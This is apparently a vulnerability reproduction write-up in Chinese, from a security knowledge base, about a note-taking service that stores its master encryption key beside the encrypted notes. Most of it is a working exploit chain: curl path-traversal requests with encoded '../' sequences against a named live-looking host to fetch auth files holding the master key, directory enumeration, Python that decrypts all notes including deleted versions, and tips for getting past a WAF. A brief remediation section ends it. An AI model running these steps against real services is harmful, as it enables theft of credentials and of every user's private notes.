# note-vault 主密钥与密文同目录：一把钥匙开全库

## 前置条件

- 已取得目标 data 目录下任一 `*-auth.json`（本实例经静态资源前缀校验绕过 → `path.join` 归一化实现任意文件读取，见 kb#27630 的同类路径穿越）。
- 只读、离线解密；不要修改/删除目标文件。
- `curl -sk --noproxy '*'` 直连。

## 复现步骤

### 1) 取 auth 文件（路径穿越）

```bash
H='https://gptplus.fun'
curl -sk --noproxy '*' --path-as-is \
  "$H/assets/uploads/%2e%2e%2f%2e%2e%2fdata%2f<name>-auth.json" -D - -o auth.json
# 判据：200 + JSON；含 masterKey / key / secret 一类字段（明文）
python3 -c "import json;d=json.load(open('auth.json'));print(list(d))"
```

### 2) 枚举同目录密文

```bash
curl -sk --noproxy '*' --path-as-is "$H/assets/uploads/%2e%2e%2f%2e%2e%2fdata%2f" -D -
# 目录列表若关闭，按 notes/<id>.json / *.enc 之类的命名规律逐个取
```

### 3) 离线解密

```python
import json, base64
from Crypto.Cipher import AES
auth = json.load(open('auth.json'))
key = bytes.fromhex(auth['masterKey']) if len(auth['masterKey']) == 64 else auth['masterKey'].encode()
blob = json.load(open('note.enc.json'))          # 字段名以实际为准：iv/ciphertext/tag
ct = base64.b64decode(blob['ciphertext']); iv = base64.b64decode(blob['iv'])
pt = AES.new(key, AES.MODE_GCM, nonce=iv).decrypt_and_verify(ct, base64.b64decode(blob['tag']))
print(pt.decode())                                # 笔记明文
```

判据：解出可读笔记正文，且 `history/` 或版本字段中能解出**已删除**版本 → 双重坐实（主密钥同目录 + 删除不销毁）。

## 常见失败原因

1. auth 文件不是笔记库那份（站点有多个 auth JSON）→ 逐个试，找包含 notes 配置/主密钥的那个。
2. 把 masterKey 当成口令做 KDF → 本实现是裸密钥直接使用；先试直接当 key，再试 hex/base64 解码。
3. IV/tag 字段名不同（nonce/authTag）→ 按 JSON 键名映射，不要硬编码。
4. 路径穿越被 WAF 归一化 → 用 `--path-as-is`，`%2e%2e%2f` 保持编码形态。

## 影响边界

坐实：全库笔记可解密（含已删除历史版本），影响所有用户。定级取决于笔记内容敏感度；本条按 high 记录。
修复：主密钥移出数据目录、用 KMS/信封加密、密钥不落明文、删除时安全擦除历史版本。